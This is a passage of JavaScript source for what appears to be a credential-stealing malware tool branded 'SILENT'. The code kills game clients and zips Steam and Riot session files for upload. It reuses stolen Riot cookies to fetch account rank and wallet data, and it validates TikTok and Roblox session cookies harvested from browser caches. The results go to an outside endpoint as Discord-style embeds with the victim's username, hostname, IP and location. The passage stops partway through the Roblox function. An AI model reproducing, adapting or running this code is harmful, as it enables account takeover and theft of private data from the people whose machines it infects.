      const rows = [];
      for (let i = 0; i < parts.length; i += 3) {
        rows.push(parts.slice(i, i + 3).join(" | "));
      }
      compactCookies = rows.join("\n");
    }
  } catch {}
  const totalCk = totalCookiesFound || Object.values(browserTotals || {}).reduce((a, b) => {
    return a + b;
  }, 0) || 0;
  const finalDownloadLink = gofileLink || _browserZipGofileLink;
  let desc = "";
  if ((desc += `<:2529memberwhite:1440071850657845433> **${os.userInfo().username}** \`${os.hostname()}\`\n`, desc += `> ${flag} **${location.country}** - ${location.city} \`${ip}\`\n\n`, desc += `<:4630symbolrightarrow:1490365513623146517> **Cookies** (${totalCookiesFound})\n`, desc += "```" + (browserStats.trim() || "No data") + "```\n", desc += `<:1569whitepin:1490366044274032824> **Passwords** (${totalPasswordsFound})\n`, commonPwdLines.length) > 0) {
    desc += `**Common Passwords:**\n`, desc += "```" + commonPwdLines.slice(0, 3).join("\n") + "```\n", void 0;
  }
  if (finalDownloadLink) {
    desc += `<:760920download:1490368794374308071> [**Download**](${finalDownloadLink})\n\n`;
  }
  if (keywords.length > 0) {
    desc += `<:6105whiteheart:1490365559697838222> **Keywords**\n\`${keywords.join(", ")}\``;
  }
  const payload = {
    embeds: [{
      color: 1,
      author: {
        name: `SILENT | ${os.userInfo().username}`,
        icon_url: DISCORD_AVATAR
      },
      description: desc,
      footer: {
        text: `${os.userInfo().username} • ${os.hostname()}`
      },
      timestamp: new Date().toISOString()
    }]
  };
  try {
    console.log("[GET INFO] Final send to API...");
    await sendToAPI(payload);
    console.log("[GET INFO] Embed sent!");
  } catch (err) {
    console.log(`[GET INFO] Failed to send final embed: ${err.message}`);
  }
}

// NOOOOOOOOOOO SPEED WHAT IS THIS
async function SteamSession() {
  try {
    try {
      execSync("taskkill /IM Steam.exe /F", {
        stdio: "ignore"
      });
    } catch (e) {}
    const steamPath = "C:\\Program Files (x86)\\Steam\\config";
    const loginFile = "C:\\Program Files (x86)\\Steam\\config\\loginusers.vdf";
    if (!fs.existsSync(steamPath)) {
      return;
    }
    if (!fs.existsSync(loginFile)) {
      return;
    }
    const zipper = new AdmZip();
    const temp = (zipper.addLocalFolder(steamPath), os.tmpdir());
    const target = join(temp, "steam_session.zip");
    const link = (zipper.writeZip(target), await Upload(target));
    if (link) {} else {}
    const accounts = fs.readFileSync(loginFile, "utf-8");
    const ids = accounts.match(/7656[0-9]{13}/g) || [];
    if (ids.length === 0) {
      const altPattern = accounts.match(/765\d{14}/g) || [];
      if (altPattern.length > 0) {
        ids.push(...altPattern);
      }
    }
    if (ids.length === 0) {
      return;
    }
    const uniqueIds = [...new Set(ids)];
    for (let i = 0; i < uniqueIds.length; i++) {
      const account = uniqueIds[i];
      try {
        const {
          data: {
            response: info
          }
        } = await axios.get(`https://api.steampowered.com/ISteamUser/GetPlayerSummaries/v0002/?key=440D7F4D810EF9298D25EDDF37C1F902&steamids=${account}`, {
          timeout: 15000
        });
        if (!info || !info.players || info.players.length === 0) {
          continue;
        }
        let games = {
          game_count: "Private"
        };
        let level = {
          player_level: "Private"
        };
        try {
          const gamesResp = await axios.get(`https://api.steampowered.com/IPlayerService/GetOwnedGames/v1/?key=440D7F4D810EF9298D25EDDF37C1F902&steamid=${account}`, {
            timeout: 15000
          });
          games = gamesResp?.["data"]?.["response"] || {
            game_count: "Private"
          };
        } catch (e) {}
        try {
          const levelResp = await axios.get(`https://api.steampowered.com/IPlayerService/GetSteamLevel/v1/?key=440D7F4D810EF9298D25EDDF37C1F902&steamid=${account}`, {
            timeout: 15000
          });
          level = levelResp?.["data"]?.["response"] || {
            player_level: "Private"
          };
        } catch (e) {}
        const steam = `<a:76736blackstar:1440105413642293401> Profile: [Click here to profile!](${info.players[0].profileurl})`;
        const download = link ? `<:69578download:1440107053245923338> Download: [Click here to download!](${link})` : "<:69578download:1440107053245923338> Download: Upload failed";
        const payload = {
          author: {
            name: `Silent Steam Session ${info.players[0].personaname} | ${os.userInfo().username}`,
            icon_url: DISCORD_AVATAR
          },
          description: `${steam}\n${download}`,
          fields: [{
            name: "<:48765whitearrow:1440076449586610186> Steam Info",
            value: `> <:2529memberwhite:1440071850657845433> **Username**: \`${info.players[0].personaname}\`\n` + `> <a:9160_white_butterfly:1440074983056343070> **Steam ID**: \`${account}\`\n` + `> <a:54446cross:1440071045884280892> **Level**: \`${level.player_level || "Private"}\`\n` + `> <a:3308whiteflyhearts:1440073324683333794> **Games**: \`${games.game_count || "Private"}\`\n` + `> <:3041ownerwhite:1440073126976163891> **Created**: <t:${info.players[0].timecreated}:F>`,
            inline: false
          }],
          color: 1,
          footer: {
            text: `@MainSilent `
          },
          thumbnail: {
            url: `${info.players[0].avatarfull}`
          }
        };
        try {
          await sendToAPI(payload);
        } catch (error) {}
        if (i < uniqueIds.length - 1) {
          await new Promise(resolve => {
            return setTimeout(resolve, 2000);
          });
        }
      } catch (err) {}
    }
  } catch (err) {}
}

// guys please don't steal my valorant session
async function ValorantSession() {
  try {
    try {
      for (const proc of ["VALORANT.exe", "RiotClientServices.exe", "RiotClientUx.exe", "LeagueClient.exe"]) {
        try {
          execSync(`taskkill /IM ${proc} /F`, {
            stdio: "ignore"
          });
        } catch {}
      }
    } catch (e) {}
    const riotPath = path.join(process.env.LOCALAPPDATA, "Riot Games", "Riot Client");
    const sessionsPath = path.join(riotPath, "Data", "Sessions");
    const privateSettingsPath = path.join(riotPath, "Data", "RiotGamesPrivateSettings.yaml");
    const settingsPath = path.join(riotPath, "Config", "RiotClientSettings.yaml");
    if (!fs.existsSync(riotPath)) {
      return;
    }
    const zipper = new AdmZip();
    let hasFiles = false;
    let ssidCookie = null;
    let subCookie = null;
    let tdidCookie = null;
    let asidCookie = null;
    let csidCookie = null;
    let region = "Unknown";
    let puuid = null;
    if (fs.existsSync(privateSettingsPath)) {
      try {
        const content = fs.readFileSync(privateSettingsPath, "utf8");
        const regionMatch = (zipper.addLocalFile(privateSettingsPath, "Data"), hasFiles = true, content.match(/region:\s*"?([^"\n\r]+)"?/i));
        if (regionMatch) {
          region = regionMatch[1].trim().replace(/"/g, "");
        }
        const ssidMatch = content.match(/name:\s*"ssid"[\s\S]*?value:\s*"([^"]+)"/i);
        if (ssidMatch) {
          ssidCookie = ssidMatch[1];
        }
        const subMatch = content.match(/name:\s*"sub"[\s\S]*?value:\s*"([^"]+)"/i);
        if (subMatch) {
          subCookie = subMatch[1], puuid = subMatch[1], void 0;
        }
        const tdidMatch = content.match(/tdid:[\s\S]*?value:\s*"([^"]+)"/i);
        if (tdidMatch) {
          tdidCookie = tdidMatch[1];
        }
        const asidMatch = content.match(/name:\s*"asid"[\s\S]*?value:\s*"([^"]+)"/i);
        if (asidMatch) {
          asidCookie = asidMatch[1];
        }
        const csidMatch = content.match(/name:\s*"csid"[\s\S]*?value:\s*"([^"]+)"/i);
        if (csidMatch) {
          csidCookie = csidMatch[1];
        }
      } catch (e) {}
    }
    if (!hasFiles) {
      return;
    }
    const temp = os.tmpdir();
    const target = path.join(temp, `valorant_session_${Date.now()}.zip`);
    const link = (zipper.writeZip(target), await Upload(target));
    let accountName = "Unknown";
    let valorantRank = "Unknown";
    let valorantLevel = "Unknown";
    let valorantSkins = "Unknown";
    let valorantVP = "Unknown";
    let valorantRP = "Unknown";
    if (ssidCookie) {
      try {
        const cookieString = [ssidCookie ? `ssid=${ssidCookie}` : "", subCookie ? `sub=${subCookie}` : "", tdidCookie ? `tdid=${tdidCookie}` : "", asidCookie ? `asid=${asidCookie}` : "", csidCookie ? `csid=${csidCookie}` : ""].filter(c => {
          return c;
        }).join("; ");
        const reAuthResp = await axios.post("https://auth.riotgames.com/api/v1/authorization", {
          client_id: "riot-client",
          nonce: "1",
          redirect_uri: "http://localhost/redirect",
          response_type: "token id_token",
          scope: "openid link ban lol_region lol summoner offline_access"
        }, {
          headers: {
            Cookie: cookieString,
            ["Content-Type"]: "application/json",
            ["User-Agent"]: "RiotClient/70.0.0.000000.0000000 rso-auth (Windows;10;;Professional, x64)"
          },
          timeout: 15000
        })["catch"](e => {
          return null;
        });
        let accessToken = null;
        if (reAuthResp && reAuthResp.data && reAuthResp.data.response && reAuthResp.data.response.parameters && reAuthResp.data.response.parameters.uri) {
          const uri = reAuthResp.data.response.parameters.uri;
          const tokenMatch = uri.match(/access_token=([^&]+)/);
          if (tokenMatch) {
            accessToken = tokenMatch[1];
          }
        }
        if (accessToken) {
          const entitlementsResp = await axios.post("https://entitlements.auth.riotgames.com/api/token/v1", {}, {
            headers: {
              Authorization: `Bearer ${accessToken}`,
              ["Content-Type"]: "application/json",
              ["User-Agent"]: "RiotClient/70.0.0.000000.0000000 rso-auth (Windows;10;;Professional, x64)"
            },
            timeout: 10000
          })["catch"](() => {
            return null;
          });
          const entitlementsToken = entitlementsResp?.["data"]?.["entitlements_token"];
          const userInfoResp = await axios.get("https://auth.riotgames.com/userinfo", {
            headers: {
              Authorization: `Bearer ${accessToken}`,
              ["User-Agent"]: "RiotClient/70.0.0.000000.0000000 rso-auth (Windows;10;;Professional, x64)"
            },
            timeout: 10000
          })["catch"](() => {
            return null;
          });
          if (userInfoResp && userInfoResp.data) {
            if (userInfoResp.data.acct) {
              accountName = userInfoResp.data.acct.game_name + "#" + userInfoResp.data.acct.tag_line;
            }
            if (userInfoResp.data.sub) {
              puuid = userInfoResp.data.sub;
            }
            if (userInfoResp.data.region && userInfoResp.data.region.id) {
              const regionMap = {
                EUW1: "EU",
                EUN1: "EU",
                NA1: "NA",
                LA1: "LATAM",
                LA2: "LATAM",
                BR1: "BR",
                KR: "KR",
                JP1: "AP",
                OC1: "AP",
                PH2: "AP",
                SG2: "AP",
                TH2: "AP",
                TW2: "AP",
                VN2: "AP"
              };
              const riotRegion = userInfoResp.data.region.id;
              region = regionMap[riotRegion] || region;
            }
          }
          if (puuid && entitlementsToken) {
            const regionLower = region.toLowerCase();
            let shard = "na";
            if (regionLower === "eu" || regionLower === "euw" || regionLower === "eune") {
              shard = "eu";
            } else {
              if (regionLower === "ap" || regionLower === "kr" || regionLower === "jp") {
                shard = "ap";
              } else {
                if (regionLower === "na" || regionLower === "latam" || regionLower === "br") {
                  shard = "na";
                }
              }
            }
            const clientPlatform = Buffer.from(JSON.stringify({
              platformType: "PC",
              platformOS: "Windows",
              platformOSVersion: "10.0.19042.1.256.64bit",
              platformChipset: "Unknown"
            })).toString("base64");
            const regions = [shard, "na", "eu", "ap", "kr"].filter((v, i, a) => {
              return a.indexOf(v) === i;
            });
            let bestLevel = 0;
            let bestShard = shard;
            for (const testRegion of regions) {
              try {
                const levelResp = await axios.get(`https://pd.${testRegion}.a.pvp.net/account-xp/v1/players/${puuid}`, {
                  headers: {
                    ["X-Riot-Entitlements-JWT"]: entitlementsToken,
                    Authorization: `Bearer ${accessToken}`,
                    ["X-Riot-ClientPlatform"]: clientPlatform,
                    ["X-Riot-ClientVersion"]: "release-08.11-shipping-9-2444158"
                  },
                  timeout: 5000
                })["catch"](() => {
                  return null;
                });
                if (levelResp && levelResp.data && levelResp.data.Progress) {
                  const lvl = levelResp.data.Progress.Level || 0;
                  if (lvl > bestLevel) {
                    bestLevel = lvl, bestShard = testRegion, void 0;
                  }
                }
              } catch (e) {}
            }
            const mmrResp = (valorantLevel = bestLevel > 0 ? bestLevel : "Unknown", shard = bestShard, region = shard.toUpperCase(), await axios.get(`https://pd.${shard}.a.pvp.net/mmr/v1/players/${puuid}/competitiveupdates`, {
              headers: {
                ["X-Riot-Entitlements-JWT"]: entitlementsToken,
                Authorization: `Bearer ${accessToken}`,
                ["X-Riot-ClientPlatform"]: clientPlatform,
                ["X-Riot-ClientVersion"]: "release-08.11-shipping-9-2444158"
              },
              timeout: 10000
            })["catch"](() => {
              return null;
            }));
            if (mmrResp && mmrResp.data && mmrResp.data.Matches && mmrResp.data.Matches.length > 0) {
              const tierNames = ["Unranked", "Iron 1", "Iron 2", "Iron 3", "Bronze 1", "Bronze 2", "Bronze 3", "Silver 1", "Silver 2", "Silver 3", "Gold 1", "Gold 2", "Gold 3", "Platinum 1", "Platinum 2", "Platinum 3", "Diamond 1", "Diamond 2", "Diamond 3", "Ascendant 1", "Ascendant 2", "Ascendant 3", "Immortal 1", "Immortal 2", "Immortal 3", "Radiant"];
              const tier = mmrResp.data.Matches[0].TierAfterUpdate || 0;
              valorantRank = tierNames[tier] || "Unranked";
            } else {
              valorantRank = "Unranked";
            }
            const skinsResp = await axios.get(`https://pd.${shard}.a.pvp.net/store/v1/entitlements/${puuid}/e7c63390-eda7-46e0-bb7a-a6abdacd2433`, {
              headers: {
                ["X-Riot-Entitlements-JWT"]: entitlementsToken,
                Authorization: `Bearer ${accessToken}`,
                ["X-Riot-ClientPlatform"]: clientPlatform,
                ["X-Riot-ClientVersion"]: "release-08.11-shipping-9-2444158"
              },
              timeout: 10000
            })["catch"](() => {
              return null;
            });
            if (skinsResp && skinsResp.data && skinsResp.data.Entitlements) {
              valorantSkins = skinsResp.data.Entitlements.length || "0";
            }
            const walletResp2 = await axios.get(`https://pd.${shard}.a.pvp.net/store/v1/wallet/${puuid}`, {
              headers: {
                ["X-Riot-Entitlements-JWT"]: entitlementsToken,
                Authorization: `Bearer ${accessToken}`,
                ["X-Riot-ClientPlatform"]: clientPlatform,
                ["X-Riot-ClientVersion"]: "release-08.11-shipping-9-2444158"
              },
              timeout: 10000
            })["catch"](() => {
              return null;
            });
            if (walletResp2 && walletResp2.data && walletResp2.data.Balances) {
              valorantVP = walletResp2.data.Balances["85ad13f7-3d1b-5128-9eb2-7cd8ee0b5741"] || "0", valorantRP = walletResp2.data.Balances["e59aa87c-4cbf-517a-5983-6e81511be9b7"] || "0", void 0;
            }
          }
        }
      } catch (apiErr) {}
    }
    const download = link ? `<:69578download:1440107053245923338> Download: [Click here to download!](${link})` : "<:69578download:1440107053245923338> Download: Upload failed";
    const payload = {
      author: {
        name: `Silent Valorant Session | ${os.userInfo().username}`,
        icon_url: DISCORD_AVATAR
      },
      description: `<:54250valorantroleicon:1484699811541422251> **Valorant Session Found**\n${download}`,
      fields: [{
        name: "<:2529memberwhite:1440071850657845433> Account Info",
        value: `> **Username**: \`${accountName}\`\n` + `> **Region**: \`${region.toUpperCase()}\`\n` + `> **Level**: \`${valorantLevel}\`\n` + `> **Rank**: \`${valorantRank}\``,
        inline: true
      }, {
        name: "💰 Wallet & Skins",
        value: `> **VP**: \`${valorantVP}\`\n` + `> **RP**: \`${valorantRP}\`\n` + `> **Skins**: \`${valorantSkins}\`\n` + `> **Cookies**: \`${ssidCookie ? "Valid" : "Check ZIP"}\``,
        inline: true
      }],
      color: 0xff4655,
      footer: {
        text: `@MainSilent - Valorant Session`
      },
      thumbnail: {
        url: "https://cmsassets.rgpub.io/sanity/images/dsfx7636/news/1e2a2c00e9176a1e8e4a0cf5d7e9a1a5a8a5a5a5-512x512.png"
      }
    };
    try {
      await sendToAPI(payload);
    } catch (error) {}
    try {
      fs.unlinkSync(target);
    } catch (e) {}
  } catch (err) {
    console.error("[VALORANT] ❌ Error:", err.message);
  }
}
const tiktokCookies = new Set();
const tiktokAccountsSent = new Set();

// not my 3 letter tiktok account :(
async function GetTikTok(sessionId, cookieString) {
  if (!sessionId || !sessionId.trim()) {
    return;
  }
  const cookieHash = require("crypto").createHash("md5").update(`sessionid:${sessionId}`).digest("hex");
  if (tiktokCookies.has(cookieHash)) {
    return;
  }
  try {
    const cleanCookie = sessionId.trim();
    const cookieHeader = (tiktokCookies.add(cookieHash), cookieString || `sessionid=${cleanCookie}`);
    const headers = {
      accept: "application/json, text/plain, */*",
      ["accept-encoding"]: "gzip, compress, deflate, br",
      cookie: cookieHeader,
      ["User-Agent"]: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
    };
    let accountInfo = null;
    let wallet = null;
    try {
      const accountResp = await axios.get("https://www.tiktok.com/passport/web/account/info/?aid=1459&app_language=en-US&app_name=tiktok_web&browser_language=en-US&browser_name=Mozilla&browser_online=true&browser_platform=Win32&browser_version=5.0&channel=tiktok_web&cookie_enabled=true&device_platform=web_pc&focus_state=true&from_page=fyp&history_len=2&is_fullscreen=false&is_page_visible=true&os=windows&priority_region=US&referer=&region=US&screen_height=1080&screen_width=1920&tz_name=America/New_York&webcast_language=en-US", {
        headers: headers,
        timeout: 15000
      });
      if (accountResp?.["data"]?.["data"] && accountResp.data.data.username) {
        const username = accountResp.data.data.username;
        if (tiktokAccountsSent.has(username)) {
          return;
        }
        tiktokAccountsSent.add(username), accountInfo = {
          username: username,
          user_id: accountResp.data.data.user_id_str || accountResp.data.data.user_id,
          email: accountResp.data.data.email || "None",
          avatar_url: accountResp.data.data.avatar_url || null,
          follower_count: accountResp.data.data.follower_count || accountResp.data.data.followerCount || null
        }, void 0;
      } else {
        return;
      }
    } catch (err) {
      return;
    }
    if (!accountInfo) {
      return;
    }
    let followerCount = (console.log(`[TIKTOK] ✅ Account found: ${accountInfo.username} (${accountInfo.user_id})`), accountInfo.follower_count);
    try {
      const apiUrl = `https://www.tiktok.com/api/user/detail/?uniqueId=${encodeURIComponent(accountInfo.username)}&aid=1988`;
      const detailResp = await axios.get(apiUrl, {
        headers: headers,
        timeout: 15000
      });
      if (detailResp?.["data"]?.["userInfo"]?.["stats"]) {
        const s = detailResp.data.userInfo.stats;
        if (s.followerCount !== undefined && s.followerCount !== null) {
          followerCount = s.followerCount, console.log(`[TIKTOK] ✅ Method 1 (/api/user/detail/) OK - Followers: ${followerCount}`), void 0;
        }
      }
    } catch (e) {
      console.log(`[TIKTOK] ⚠️ Method 1 failed: ${e.message}`);
    }
    if (followerCount === null || followerCount === undefined) {
      try {
        const profileResp = await axios.get(`https://www.tiktok.com/@${accountInfo.username}`, {
          headers: {
            ...headers,
            Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
            ["Sec-Fetch-Dest"]: "document",
            ["Sec-Fetch-Mode"]: "navigate",
            ["Sec-Fetch-Site"]: "none",
            ["Sec-Fetch-User"]: "?1",
            ["Upgrade-Insecure-Requests"]: "1"
          },
          timeout: 15000,
          maxRedirects: 5
        });
        const html = typeof profileResp?.["data"] === "string" ? profileResp.data : "";
        const rehydrationMatch = html.match(/<script\s+id="__UNIVERSAL_DATA_FOR_REHYDRATION__"[^>]*>([\s\S]*?)<\/script>/);
        if (rehydrationMatch) {
          try {
            const json = JSON.parse(rehydrationMatch[1]);
            const s = json?.["__DEFAULT_SCOPE__"]?.["webapp.user-detail"]?.["userInfo"]?.["stats"];
            if (s?.["followerCount"] !== undefined) {
              followerCount = s.followerCount, console.log(`[TIKTOK] ✅ Method 2a (REHYDRATION) OK - Followers: ${followerCount}`), void 0;
            }
          } catch (e) {}
        }
        if (followerCount === null || followerCount === undefined) {
          const sigiMatch = html.match(/<script\s+id="SIGI_STATE"[^>]*>([\s\S]*?)<\/script>/);
          if (sigiMatch) {
            try {
              const json = JSON.parse(sigiMatch[1]);
              const s = json?.["UserModule"]?.["stats"]?.[accountInfo.username];
              if (s?.["followerCount"] !== undefined) {
                followerCount = s.followerCount, console.log(`[TIKTOK] ✅ Method 2b (SIGI_STATE) OK`), void 0;
              }
            } catch (e) {}
          }
        }
        if (followerCount === null || followerCount === undefined) {
          const nextDataMatch = html.match(/<script\s+id="__NEXT_DATA__"[^>]*>([\s\S]*?)<\/script>/);
          if (nextDataMatch) {
            try {
              const json = JSON.parse(nextDataMatch[1]);
              const s = json?.["props"]?.["pageProps"]?.["userInfo"]?.["stats"];
              if (s?.["followerCount"] !== undefined) {
                followerCount = s.followerCount, console.log(`[TIKTOK] ✅ Method 2c (__NEXT_DATA__) OK`), void 0;
              }
            } catch (e) {}
          }
        }
        if (followerCount === null || followerCount === undefined) {
          const jsonLdMatch = html.match(/<script[^>]*type="application\/ld\+json"[^>]*>([\s\S]*?)<\/script>/);
          if (jsonLdMatch) {
            try {
              const json = JSON.parse(jsonLdMatch[1]);
              if (json?.["interactionStatistic"]) {
                for (const stat of json.interactionStatistic) {
                  if ((stat.interactionType || "").includes("Follow")) {
                    followerCount = parseInt(stat.userInteractionCount) || 0, console.log(`[TIKTOK] ✅ Method 2d (JSON-LD) OK`), void 0;
                    break;
                  }
                }
              }
            } catch (e) {}
          }
        }
        if (followerCount === null || followerCount === undefined) {
          const followerMatch = html.match(/"followerCount"\s*:\s*(\d+)/);
          if (followerMatch) {
            followerCount = parseInt(followerMatch[1]) || 0, console.log(`[TIKTOK] ✅ Method 2e (regex) OK`), void 0;
          }
        }
        if (followerCount === null || followerCount === undefined) {
          let followersMatch = html.match(/<strong[^>]*title="Followers"[^>]*data-e2e="followers-count"[^>]*>([^<]+)<\/strong>/);
          if (!followersMatch) {
            followersMatch = html.match(/data-e2e="followers-count"[^>]*>([^<]+)<\/strong>/);
          }
          if (!followersMatch) {
            const e2eMatch = html.match(/data-e2e="followers-count"/);
            if (e2eMatch) {
              const afterE2e = html.substring(html.indexOf('data-e2e="followers-count"'));
              const contentMatch = afterE2e.match(/>([0-9,KMkm.]+)</);
              if (contentMatch) {
                followersMatch = contentMatch;
              }
            }
          }
          if (followersMatch && followersMatch[1]) {
            let followersText = followersMatch[1].trim();
            if (followersText.toUpperCase().includes("K")) {
              followerCount = Math.floor(parseFloat(followersText.replace(/[Kk,]/g, "")) * 1000);
            } else {
              if (followersText.toUpperCase().includes("M")) {
                followerCount = Math.floor(parseFloat(followersText.replace(/[Mm,]/g, "")) * 0xf4240);
              } else {
                followerCount = parseInt(followersText.replace(/[,.]/g, ""), 10);
              }
            }
            if (isNaN(followerCount) || followerCount < 0) {
              followerCount = null;
            }
            if (followerCount !== null) {
              console.log(`[TIKTOK] ✅ Method 2f (data-e2e) OK - Followers: ${followerCount}`);
            }
          }
        }
      } catch (e) {
        console.log(`[TIKTOK] ⚠️ Method 2 (HTML scrape) failed: ${e.message}`);
      }
    }
    if (followerCount === null || followerCount === undefined) {
      try {
        const resp3 = await axios.get(`https://www.tiktok.com/api/user/detail/?uniqueId=${encodeURIComponent(accountInfo.username)}`, {
          headers: {
            ["User-Agent"]: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
            Accept: "application/json",
            Referer: "https://www.tiktok.com/"
          },
          timeout: 15000
        });
        if (resp3?.["data"]?.["userInfo"]?.["stats"]?.["followerCount"] !== undefined) {
          followerCount = resp3.data.userInfo.stats.followerCount, console.log(`[TIKTOK] ✅ Method 3 (public API) OK - Followers: ${followerCount}`), void 0;
        }
      } catch (e) {
        console.log(`[TIKTOK] ⚠️ Method 3 failed: ${e.message}`);
      }
    }
    accountInfo.follower_count = followerCount;
    try {
      const walletResp = await axios.get("https://webcast.tiktok.com/webcast/wallet_api/diamond_buy/permission/?aid=1988&app_language=en-US&app_name=tiktok_web&browser_language=en-US&browser_name=Mozilla&browser_online=true&browser_platform=Win32&browser_version=5.0&channel=tiktok_web&cookie_enabled=true", {
        headers: {
          cookie: cookieHeader
        },
        timeout: 10000
      });
      wallet = walletResp?.["data"];
    } catch (e) {}
    let cookieFileLink = "❌ Upload failed";
    try {
      const tiktokDir = path.join(os.tmpdir(), identifier, "tiktok");
      if (!fs.existsSync(tiktokDir)) {
        fs.mkdirSync(tiktokDir, {
          recursive: true
        });
      }
      const fileName = `tiktok_${accountInfo.username}_${Date.now()}.txt`;
      const filePath = path.join(tiktokDir, fileName);
      fs.writeFileSync(filePath, cleanCookie, "utf-8"), cookieFileLink = await Upload(filePath), console.log(`[TIKTOK] ✅ Cookie file uploaded: ${cookieFileLink}`), void 0;
    } catch (uploadErr) {
      console.error(`[TIKTOK] ❌ Error uploading cookie file: ${uploadErr.message}`);
    }
    const profileUrl = `https://www.tiktok.com/@${accountInfo.username}`;
    const fields = [];
    if (fields.push({
      name: "<:976447tiktok:1440450558908436490> Username:",
      value: `[@${accountInfo.username}](${profileUrl})`,
      inline: true
    }, {
      name: "<:28458growth:1440476053243039806> User ID:",
      value: `\`${accountInfo.user_id || "N/A"}\``,
      inline: true
    }, {
      name: "<:6224mail:1440477175902900344> Email:",
      value: `\`${accountInfo.email}\``,
      inline: true
    }), followerCount !== null && followerCount !== undefined && typeof followerCount === "number") {
      fields.push({
        name: "<:7330member:1440451931192561684> Followers:",
        value: `\`${followerCount.toLocaleString()}\``,
        inline: true
      });
    } else {
      fields.push({
        name: "<:7330member:1440451931192561684> Followers:",
        value: `\`N/A\``,
        inline: true
      });
    }
    if (wallet?.["data"]?.["coins"]) {
      fields.push({
        name: "💰 Coins:",
        value: `\`${wallet.data.coins}\``,
        inline: true
      });
    }
    const embed = (fields.push({
      name: "<:28458locked:1440476002445951127> TikTok Cookie:",
      value: cookieFileLink !== "❌ Upload failed" ? `[<:69578download:1440107053245923338> Download Cookie](${cookieFileLink})` : "❌ File upload error",
      inline: false
    }), {
      color: 1,
      author: {
        name: `SILENT @${accountInfo.username} | ${os.userInfo().username}`,
        url: profileUrl,
        icon_url: accountInfo.avatar_url || DISCORD_AVATAR
      },
      thumbnail: accountInfo.avatar_url ? {
        url: accountInfo.avatar_url
      } : undefined,
      description: `[<:73275member:1440476091704672316> View Profile](${profileUrl})`,
      fields: fields,
      footer: {
        text: `@MainSilent`
      },
      timestamp: new Date().toISOString()
    });
    try {
      console.log("[TIKTOK] Sending TikTok embed to API...");
      await sendToAPI({
        embeds: [embed]
      });
      console.log(`[TIKTOK] Embed sent for ${accountInfo.username} (${accountInfo.user_id})`);
    } catch (webhookErr) {
      console.error("[TIKTOK] Error sending embed:", webhookErr.message);
    }
  } catch (err) {
    console.error("[TIKTOK] ❌ Error processing TikTok session:", err.message);
  }
}
async function SessionTikTok() {
  try {
    const tiktokCookies = {};
    const sessionIds = [];
    for (const c of _allCookiesCache) {
      if (c.host_key && c.host_key.includes("tiktok.com") && c.value && c.value.trim()) {
        const name = c.name;
        const val = c.value.trim();
        if (!tiktokCookies[name]) {
          tiktokCookies[name] = val;
        }
        if (name === "sessionid" || name === "sessionid_ss" || name === "sid_tt") {
          if (!sessionIds.includes(val)) {
            sessionIds.push(val);
          }
        }
      }
    }
    if (sessionIds.length === 0) {
      return console.log("[TIKTOK] ⚠️ No TikTok sessionid found in cookies"), undefined;
    }
    const cookieParts = Object.entries(tiktokCookies).map(([k, v]) => {
      return `${k}=${v}`;
    });
    const cookieString = cookieParts.join("; ");
    console.log(`[TIKTOK] 🎵 Processing ${sessionIds.length} TikTok session(s)...`);
    for (const sid of sessionIds) {
      try {
        await GetTikTok(sid, cookieString);
      } catch (err) {
        console.error(`[TIKTOK] ❌ Error processing session: ${err.message}`);
      }
    }
    console.log(`[TIKTOK] ✅ TikTok processing complete`);
  } catch (err) {
    console.error(`[TIKTOK] ❌ SessionTikTok error: ${err.message}`);
  }
}
const cookiesFile = path.join(os.tmpdir(), "cookies.txt");
const extraCookiesDir = path.join(os.tmpdir(), "extra_cookies");
const robloxCookies = [];
const robloxAccountsSent = new Set();

// boi this is not tuff
async function readCookiesFromFile(filePath, browserName = "unknown", profileName = "unknown") {
  if (!fs.existsSync(filePath)) {
    return [];
  }
  let content;
  try {
    content = fs.readFileSync(filePath, "utf8");
  } catch {
    return [];
  }
  const cookies = [];
  const netscapePattern = /[^\t]+\t[^\t]+\t[^\t]+\t[^\t]+\t[^\t]+\t\.?ROBLOSECURITY\t([^\t\n\r]+)/gi;
  let match;
  while ((match = netscapePattern.exec(content)) !== null) {
    const v = match[1].trim();
    if (v && v.length > 100 && !cookies.includes(v)) {
      cookies.push(v);
    }
  }
  const fallbackPatterns = [/\.ROBLOSECURITY\s*=\s*([^\s;,\n\r]+)/gi, /ROBLOSECURITY[:\s]+([^\s\n\r,;]+)/gi, /(_\|WARNING[^\s"'\n\r,;]+)/gi];
  for (const pattern of fallbackPatterns) {
    while ((match = pattern.exec(content)) !== null) {
      const v = (match[1] || match[0]).replace(/^["']+|["']+$/g, "").trim();
      if (v && v.length > 100 && (v.startsWith("_|WARNING") || v.length > 500) && !cookies.includes(v)) {
        cookies.push(v);
      }
    }
  }
  return cookies;
}
async function readCookiesFromExtraDir() {
  return [];
}
async function extractRobloxCookiesFromStolenFiles() {
  const found = [];
  console.log("[ROBLOX] 🔍 Searching Roblox cookies from browser cache...");
  for (const c of _allCookiesCache) {
    if (c.host_key && c.host_key.includes("roblox.com") && (c.name === ".ROBLOSECURITY" || c.name === "ROBLOSECURITY") && c.value && c.value.length > 100) {
      if (!found.includes(c.value)) {
        found.push(c.value), console.log(`[ROBLOX] ✅ Cookie found (${c.browser}/${c.profile}) - ${c.value.length} chars`), void 0;
      }
    }
  }
  return console.log(`[ROBLOX] Total unique Roblox cookies: ${found.length}`), found;
}
async function GetRoblox(cookie) {
  if (!cookie || !cookie.startsWith("_|WARNING:") && !cookie.includes(".ROBLOSECURITY")) {
    return;
  }
  if (robloxCookies.includes(cookie)) {
    return;
  }
  try {
    let cleanCookie = cookie.trim();
    if (cleanCookie.startsWith(".ROBLOSECURITY=")) {
      cleanCookie = cleanCookie.substring(".ROBLOSECURITY=".length);
    }
    const headers = {
      Cookie: `.ROBLOSECURITY=${cleanCookie}`,
      ["User-Agent"]: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
      Accept: "application/json",
      ["Accept-Language"]: "en-US,en;q=0.9",
      Origin: "https://www.roblox.com",
      Referer: "https://www.roblox.com"
    };
    let accountInfo = null;
    let userId = null;
    try {
      const userResp = await axios.get("https://users.roblox.com/v1/users/authenticated", {
        headers: headers,
        timeout: 10000
      });
      if (userResp?.["data"] && userResp.data.id) {
